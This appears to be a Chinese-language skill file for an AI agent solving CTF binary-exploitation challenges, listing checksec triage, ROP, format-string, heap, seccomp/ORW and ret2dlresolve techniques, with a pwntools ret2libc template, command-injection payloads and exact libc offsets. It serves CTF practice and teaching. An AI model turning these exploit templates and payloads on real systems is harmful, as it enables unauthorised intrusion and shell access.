---
name: ctf-pwn
description: CTF Pwn/二进制利用手法库。checksec 判读、栈溢出/ROP、格式化字符串、整数/堆利用、libc 泄漏、seccomp 与 ORW、栈迁移，附 pwntools 模板。附件是 ELF/PE 且配合 nc 服务时调用。
---

# CTF Pwn（二进制利用）

## 何时进入

- 附件是 ELF/PE，题面给了 `nc host port` 或本地运行会读输入。
- 保护开启情况已知或待查（先 `checksec`）。

## 0. 三十秒定位

```bash
file ./chall && checksec --file=./chall
readelf -hl ./chall | head -40          # PIE/RELRO/NX/Canary/架构
strings -a ./chall | grep -iE 'flag|/bin/sh|system'
./chall                                  # 先跑一遍看交互
ldd ./chall                              # libc 版本（给了 libc.so.6 必须用附件版本）
```

| 项 | 关闭时的利用空间 |
|---|---|
| NX disabled | 直接跳 shellcode，或 mprotect 后跳 |
| Canary found | 需泄漏 canary（%p、puts 越界、栈残留） |
| PIE disabled | 固定地址，gadget 直接写 |
| No/Partial RELRO | 可写 GOT，__free_hook/__malloc_hook/GOT 劫持可用 |
| Full RELRO | 只能打栈/堆/exit_funcs/_IO_file |

## 1. 手法矩阵

### 栈溢出
- 找偏移：`cyclic 200` → crash → `cyclic -l` 或 `pattern offset`。
- ret2text / ret2syscall（`pop rdi;rsi;rdx;syscall`，`execve("/bin/sh",0,0)`）。
- ret2libc：泄漏 puts/write 真实地址 → 减偏移得 base → 二进栈打 `system("/bin/sh")`。
- 栈迁移：`leave;ret` 或 `pop rsp;ret` 迁到 .bss/堆；**16 字节溢出 + 无泄漏**时找 `sub rsp,imm;ret` 搬回自己的栈缓冲（见下方「关键坑」）。
- ret2csu：64 位缺 gadget 用 `__libc_csu_init`。

### 格式化字符串
```python
p.sendline(b'%7$p')                      # 定位栈偏移
p.sendline(fmtstr_payload(6, {elf.got['printf']: elf.plt['system']}))
```

### 堆
| 手法 | glibc | 关键点 |
|---|---|---|
| fastbin dup/double free | 全版本 | free(a);free(b);free(a)，校验 size/fd |
| tcache poisoning | ≥2.26 | 改 next；≥2.32 处理 safe-linking（next>>12） |
| unsorted bin leak | 全版本 | free 大块读 main_arena 偏移得 libc |
| tcache stashing unlink | 2.27–2.31 | 小/大 bin 交叉写 |
| house of force/orange | 旧版 | top chunk / _IO_FILE 链（看版本 vtable 校验） |

### 沙箱
`seccomp-tools dump ./chall` 看允许 syscall；只有 read/write/open 打 **ORW**（open/read/write 读 /flag）。坑：execve 禁但 execveat 允许；open 禁但 openat 允许。

### 其他
整数溢出越界读写、off-by-one/null 改 size、2.31+ 全开题打 _IO_FILE/exit_funcs/setcontext。

## 2. pwntools 模板

```python
from pwn import *
context(log_level='debug', arch='amd64', os='linux')
io = process('./chall')                  # 远程 remote('host', port)
elf = ELF('./chall'); libc = ELF('./libc.so.6')
sl, ru = io.sendline, io.recvuntil

sl(b'%7$p'); leak = int(ru(b'\n')[:-1], 16)
libc.address = leak - libc.sym['puts']
rop = ROP(libc); rop.raw(rop.ret); rop.call(libc.sym['system'], [next(libc.search(b'/bin/sh'))])
sl(flat({0x48: rop.chain()})); io.interactive()
```

## 3. 关键坑（沉淀真实失败）

- **栈对齐**：`system` 里 `movaps` 崩时，payload 前多塞一个 `ret`（双 ret）。
- **libc 版本不对**：远程用题目给的 `libc.so.6`，别用本机；`patchelf --set-interpreter` 对齐。
- **read 竞态**：payload + 后续数据（如 "/bin/sh\0"）要**一次性 send**，否则 `read` 可能只读到部分字节导致溢出不完整。
- **16 字节溢出 + 无泄漏**：常规 `leave;ret` 迁 .bss 会因 bss 空而失败；找函数尾部的 `sub rsp,imm;ret`（或 `add rsp,-imm;ret`）把 rsp 搬回**自己的栈缓冲**，ROP 链直接躺在缓冲里执行，无需知道绝对地址。链前按落点垫偏移。
- **IO 缓冲**：`recvuntil` 卡住多半是提示结尾不是换行；先 `recv(timeout=1)` 看真实返回。
- **一次性服务**：连接断开状态重置，脚本要一次跑通。
- **flag 位置**：有 shell 先 `cat /flag* /home/*/flag*; env | grep -i flag`；远程 `/dev/null` 常不可写，别用 `2>/dev/null`。
- **flag 前缀**：看平台（flag{ / DASCTF{ / CTF2{ / NSSCTF{ / SYC{ ...），别死磕 flag{。
- **libc 2.23 偏移**：`libc6_2.23-0ubuntu11.3_amd64` 的 `puts=0x6f6a0`（**不是常见的 0x6f690**，puts 页内是 0x6a0）、`system=0x453a0`、`str_bin_sh=0x18ce57`。判 libc 版本：泄漏 puts 后按低 12 位查 libc.rip（`POST /api/find`，body `{"symbols":{"puts":"6a0"}}`，**必须带 User-Agent 否则空响应**）。
- **ret2text 跳过 push rbp**：后门是 `push rbp; ...; system("/bin/sh")` 时，直接 ret 到入口会因 `push rbp` 使 `call system` 前 `rsp%16==8`，glibc `movaps` 崩；ret 到入口+1（跳过 `push rbp`）保持 `rsp%16==0`。
- **ROP 空间不够塞 ret 时，ret 到 `call system` 指令**：栈溢出只够 3 个 qword（`pop rdi;ret` + `arg` + `system`），直接 ret 到 `system@plt` 时进入点 `rsp%16==0` 会 `movaps` 崩，又没空间塞对齐 ret。解法：ret 到某个已有 `call system` 指令（如程序里本来就有的 `system("/bin/date")` 函数体内的 `call _system`），让真正的 `call` 压入返回地址，进入 system 时 `rsp%16==8`（符合 ABI），免去对齐 ret。final2 即此手法（ret 到 0x4006f4 `call _system`）。
- **命令注入型 pwn**：程序 `system(sprintf("echo \"%s\"", 输入))` 直接把输入拼进命令时，用 `"; sh #\x00` 闭合引号 + 分号注入 `/bin/sh` + `#` 注释尾引号。别只盯内存破坏，`system` 调用点就是注入面。
- **栈变量覆盖**：`read` 越界覆盖相邻栈变量（随机 `gift`/`key` 判定变量）时，算变量到缓冲的偏移，覆盖成已知值再配合输入绕过比较，无需打返回地址。
- **token 后门**：`scanf("%s")` 读全局缓冲 + `strlen/strcmp` 校验 token 通过后直接 `system("/bin/sh")`，构造满足长度/前后缀的 token 即可，无溢出。
- **vm 保护题（vmcode 逆向）**：附件是「解释器 ELF + vmcode 字节码」时，先还原 vm 指令集（opcode 分发、寄存器/栈布局、syscall 原语），再反汇编 vmcode 找逻辑漏洞（vm 栈溢出/越界读写）。利用点常在 vm 自身的 syscall 原语——如 opcode `syscall(sysno, code+r0, r1, r2)` 把 r0 当 `code_base+r0` 指针、r1/r2 直接传（可设 NULL argv/envp），直接 `execve("/bin/sh")`，无需 host 泄漏/libc。
- **ret2shellcode 用 push-free shellcode**：`jmp rsp` 后 rsp 紧贴 shellcode，push 型 shellcode 下压栈会写穿自己的尾部（自覆盖 SIGILL）；改用 push-free + `lea rdi,[rsp-imm]` 引用预置在缓冲里的字符串。
- **扫描器/题面保护标注可能错**：`checksec` 实测为准——jmp_where 题面写 NX 开但实测 `GNU_STACK=RWE`（栈可执行），才有 ret2shellcode 路线。
- **无泄漏函数时用 ret2dlresolve**：导入表只有 `read/scanf`（无 `puts/write/printf`）无法泄漏 libc，用 `Ret2dlresolvePayload(elf, symbol='system', args=['/bin/sh'])` 走 `_dl_runtime_resolve`，**libc 版本无关**（远程 2.23/本地 2.43 都通）。坑：`_dl_fixup` 需要链**下方**有可写栈，dlresolve 数据别放 .bss 低位（会撞 RELRO 只读边界），先 `leave;ret` pivot 到高位 .bss（如 0x804a900）留 ~2KB。
- **glibc 2.23 小版本 puts 偏移差 0x10**：`libc6_2.23-0ubuntu11_amd64` 的 `puts=0x6f690`/`system=0x45390`/`str_bin_sh=0x18cd57`；而 `libc6_2.23-0ubuntu11.3_amd64`（上文那条 0x6f6a0）是 `puts=0x6f6a0`/`system=0x453a0`/`str_bin_sh=0x18ce57`，**同一大版本全差 0x10**。泄漏 puts 后按**低 12 位**（0x690 vs 0x6a0）用 libc.rip 精确定版（`POST /api/find` body `{"symbols":{"puts":"690"}}`，必须带 `User-Agent` 否则空响应），再取该版本的 system/str_bin_sh，别死套一个偏移。
- **栈迁移到 .bss 低位会破坏 stdio 重定位槽**：pivot 到 `.bss` 低位（如 0x4040a0）后直接调 `puts/system`，其内部需要 rsp 下方 ~0x120+ 字节栈空间，会一路写到相邻的 `stdout/stdin/stderr`（COPY 重定位槽，通常就在 bss 开头 0x4040xx）导致崩溃。解法：先 ret2csu `read` 把真正链加载到**高位 .bss**（留足 ~2KB 可写空间）再 `leave;ret` 迁过去。
- **glibc 2.23 同一大版本内 open/read/write 可能差 0x40**：`0ubuntu11.2` 的 `open=0xf70f0/read=0xf7310/write=0xf7370`，`0ubuntu11.3` 的 `open=0xf7130/read=0xf7350/write=0xf73b0`（各 +0x40），而 `puts=0x6f6a0` 两版相同。所以**只泄漏 puts 无法区分 11.2/11.3**，要再泄漏 `read@got`/`write@got` 按低 12 位（0x310 vs 0x350）定版，否则 ORW 的 read/write 跳错地址读空。
- **/flag 可能是占位假 flag，真实 flag 在环境变量 FLAG**：CTF2 动态靶机有时 `/flag` 内容是题目自带的占位（如 `flag{flag_test}`），真实 `CTF2{...}` 通过环境变量 `FLAG` 注入；且最小化容器 `/proc/self/environ`、`/etc/passwd` 常不可读。解法：ROP 调 `getenv("FLAG")` 再 `puts(返回值)`。没有干净 `mov rdi,rax;ret` 时，用 `mov rsi,rbx;mov rdi,rax;call rcx`（libc 2.23 偏移 0x87824，前面 `add bl,al` 无害）+ `pop rcx;pop rbx;pop rbp;pop r12;ret`（0x10203b）把 rcx 设成 puts@plt。
- **解释器/esolang 的 tape 指针 signed 无下界检查 → 越界写栈返回地址**：brainfuck 等自定义解释器的 tape 指针若只查上界（如 `<=0xFFFE`）不查下界，`左移`指令可把指针移到负索引读写**解释器自己的栈帧**。利用：算 tape_base 与返回地址的偏移（返回地址常在 `tape_base - 8`），用「左移 N 次 + 单字节加 M」部分覆写返回地址低字节 ret2win。坑：跳后门时若入口是 `push rbp;...;call system`，要跳**入口+1**（跳过 push rbp）保证 `call system` 时 rsp%16==0，否则 glibc movaps 崩。
- **i386 ret2dlresolve 时 read@plt 低字节是空格会被 scanf 截断**：32 位 dlresolve 的 ROP 若 `read@plt`/某地址低字节是 0x20（空格），用 `scanf("%s")` 写入 payload 会被当空白截断 → ROP 链不经过 read，直接走 `plt0` + 假重定位偏移触发 `_dl_runtime_resolve`。另：i386 的 system 需要 ~1.5KB 栈，pivot 到 bss 高位（别撞 RELRO 只读边界）。
- **ARM Thumb 模式位 + rand 加密溢出字节**：ARM 32 位 `POP {PC}` 加载返回地址时 **bit[0] 决定 Thumb/ARM 态**，跳 Thumb 函数必须 `addr|1` 否则 SIGILL。溢出字节若被 `key ^ 输入` 加密且 `key=35*(rand()%5)`、`srand(time(NULL))` 播种，glibc 的 `rand()` 是纯 C 实现跨架构一致，用 ctypes 调本机 glibc 按 time 窗口预测 key（key 只有 5 取值），逐个尝试。
- **glibc 2.27 unsorted bin 泄漏偏移是 main_arena+0x60，不是 2.23 的 +0x58**：2.23 `main_arena=0x3c4b20`、unsorted bin 泄漏 `0x3c4b78`（low12 `0xb78`）；2.27 `main_arena=0x3ebc40`（`__malloc_hook 0x3ebc30 + 0x10`）、泄漏 `0x3ebca0`（low12 `0xca0`）。用 free 大 chunk 泄漏的低 12 位定版（0xb78=2.23 / 0xca0=2.27），别死套 2.23 偏移。判版本更直接：2.27+ 有 tcache（free 小 chunk 进 tcache 不触发 fastbin/unsorted 行为）。
- **2.27 有 tcache，fastbin attack 要改 tcache poisoning**：2.27 tcache 的 fd 直接指向下一个 chunk 的 **user data**（2.23 fastbin 的 fd 指向 header），且 tcache **不校验 size**、无 double-free 检测。所以 tcache poisoning 更简单：`free(a)` 后 `change(a, p64(target))` 直接改 fd 指向 `target`（user data 地址），两次 malloc 后第二次返回 `target`。写 `__malloc_hook` 时 target 直接用 `__malloc_hook`（16 字节对齐），不需要 2.23 的 `__malloc_hook-0x23` fake size 技巧。

## 4. 完成定义

- **有 flag**：`research_status` 提交完整 exp（脚本文件路径）+ 关键地址/偏移 + flag 原文 + 证据回显。
- **无 flag**：说明已确认的漏洞点，阻塞在「泄漏不出来 / 缺 gadget / 无可用 syscall / 缺 libc」，并给下一步需要的材料。未拿到 flag 本身**不构成阻塞**。
